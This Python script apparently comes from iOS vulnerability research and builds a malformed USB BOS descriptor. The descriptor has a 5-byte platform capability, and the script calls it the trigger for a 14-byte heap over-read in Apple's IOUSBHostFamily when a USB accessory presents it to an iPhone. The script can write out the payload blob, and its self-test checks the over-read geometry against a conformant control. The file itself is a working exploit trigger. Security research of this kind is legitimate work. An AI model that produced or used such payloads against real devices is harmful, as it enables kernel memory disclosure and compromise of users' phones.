#!/usr/bin/env python3
"""Malformed BOS blob for the IOUSBHostFamily platform-capability over-read.

[INPUT]: stdlib only (argparse, pathlib, struct). Reads nothing.
[OUTPUT]: build_bos()/build_conformant() -> bytes, parse_bos() -> list of caps,
           --emit writes the raw blob, --self-test returns 0/1.
[POS]: lab/usb is the accessory-side trigger set for root16e lead 28. This file
       is the only producer of the malformed descriptor; it never touches a
       device. The consumer is whatever USB device stack presents the blob to
       the iPhone's USB-C port.
"""

import argparse
import struct
import sys
from pathlib import Path

# ---------------------------------------------------------------- descriptors

BOS_TYPE = 0x0F
DEVICE_CAP_TYPE = 0x10
CAP_USB2_EXT = 0x02
CAP_PLATFORM = 0x05

# bLength 7, type 0x10, subtype 2, bmAttributes 0, no LPM.
USB2_EXT = bytes([0x07, DEVICE_CAP_TYPE, CAP_USB2_EXT, 0, 0, 0, 0])

# bLength 5 is legal for the walker (>= 3) and illegal for the spec (0x14).
# The finder at 0xa6287cc compares 16 bytes at desc+4 regardless of bLength.
PLATFORM_SHORT = bytes([0x05, DEVICE_CAP_TYPE, CAP_PLATFORM, 0x00, 0x00])

# Spec-conformant control: 4 header bytes + 16 UUID bytes.
PLATFORM_FULL = bytes([0x14, DEVICE_CAP_TYPE, CAP_PLATFORM, 0x00]) + bytes(16)


def _bos(caps):
    body = b"".join(caps)
    total = 5 + len(body)
    return struct.pack("<BBHB", 5, BOS_TYPE, total, len(caps)) + body


def build_bos():
    """Three USB 2.0 extension caps, then the 5-byte platform cap last.

    total = 5 + 7 + 7 + 7 + 5 = 31, which IOMalloc rounds to a 0x20 block.
    The UUID compare reads [30, 46), i.e. 14 bytes past that block.
    """
    return _bos([USB2_EXT, USB2_EXT, USB2_EXT, PLATFORM_SHORT])


def build_conformant():
    return _bos([USB2_EXT, USB2_EXT, USB2_EXT, PLATFORM_FULL])


def parse_bos(blob):
    if len(blob) < 5:
        raise ValueError("short BOS header")
    blen, btype, total, ncaps = struct.unpack_from("<BBHB", blob, 0)
    if blen != 5 or btype != BOS_TYPE:
        raise ValueError("not a BOS header")
    if total != len(blob):
        raise ValueError("wTotalLength %d != blob %d" % (total, len(blob)))
    caps, off = [], 5
    while off < len(blob):
        clen = blob[off]
        if clen < 3 or off + clen > len(blob):
            raise ValueError("bad capability bLength %d at %d" % (clen, off))
        caps.append(
            {
                "offset": off,
                "bLength": clen,
                "type": blob[off + 1],
                "subtype": blob[off + 2],
            }
        )
        off += clen
    if len(caps) != ncaps:
        raise ValueError("bNumDeviceCaps %d != walked %d" % (ncaps, len(caps)))
    return caps


def iomalloc_block(n):
    """IOMalloc size class: round up to 0x20, minimum 0x20."""
    return max(0x20, (n + 0x1F) & ~0x1F)


def overread(blob):
    """Where the 16-byte UUID compare lands, and what leaves the block."""
    caps = parse_bos(blob)
    last = caps[-1]
    start = last["offset"] + 4
    end = start + 16
    block = iomalloc_block(len(blob))
    return {
        "total": len(blob),
        "block": block,
        "cap_offset": last["offset"],
        "cap_blen": last["bLength"],
        "read": (start, end),
        "past_blob": max(0, end - len(blob)),
        "past_block": max(0, end - block),
    }


# ---------------------------------------------------------------- self-test

def self_test():
    ok = True

    def check(name, cond, detail=""):
        nonlocal ok
        print("%-46s %s %s" % (name, "PASS" if cond else "FAIL", detail))
        ok = ok and cond

    blob = build_bos()
    caps = parse_bos(blob)
    r = overread(blob)

    check("blob length is 31", len(blob) == 31, "len=%d" % len(blob))
    check("header wTotalLength matches", blob[2:4] == struct.pack("<H", len(blob)))
    check("4 capabilities walked", len(caps) == 4, "n=%d" % len(caps))
    check("platform cap is last", caps[-1]["subtype"] == CAP_PLATFORM)
    check("platform cap bLength is 5", caps[-1]["bLength"] == 5)
    check("allocator block is 0x20", r["block"] == 0x20, "block=%#x" % r["block"])
    check("UUID read starts at 30", r["read"][0] == 30, "start=%d" % r["read"][0])
    check("UUID read ends at 46", r["read"][1] == 46, "end=%d" % r["read"][1])
    check("14 bytes leave the block", r["past_block"] == 14, "past=%d" % r["past_block"])

    full = build_conformant()
    rf = overread(full)
    check("conformant control has no over-read", rf["past_block"] == 0,
          "past=%d" % rf["past_block"])
    check("conformant control bLength is 0x14", rf["cap_blen"] == 0x14)

    # 24C5058a rejects bLength < 0x14 before the compare (0x8f09e30).
    check("short cap is rejected by the 24C5058a guard", r["cap_blen"] < 0x14)

    print("\n%s" % ("ALL CHECKS PASS" if ok else "FAILURES PRESENT"))
    return 0 if ok else 1


def main(argv=None):
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--emit", type=Path, help="write the malformed blob here")
    ap.add_argument("--emit-conformant", type=Path, help="write the control blob")
    ap.add_argument("--self-test", action="store_true")
    a = ap.parse_args(argv)

    if a.self_test:
        return self_test()
    blob = build_bos()
    if a.emit:
        a.emit.write_bytes(blob)
        print("wrote %s (%d bytes)" % (a.emit, len(blob)))
    if a.emit_conformant:
        a.emit_conformant.write_bytes(build_conformant())
        print("wrote %s" % a.emit_conformant)
    if not a.emit and not a.emit_conformant:
        print(blob.hex(" "))
        r = overread(blob)
        print("total=%d block=%#x uuid_read=[%d,%d) past_block=%d"
              % (r["total"], r["block"], r["read"][0], r["read"][1], r["past_block"]))
    return 0


if __name__ == "__main__":
    sys.exit(main())
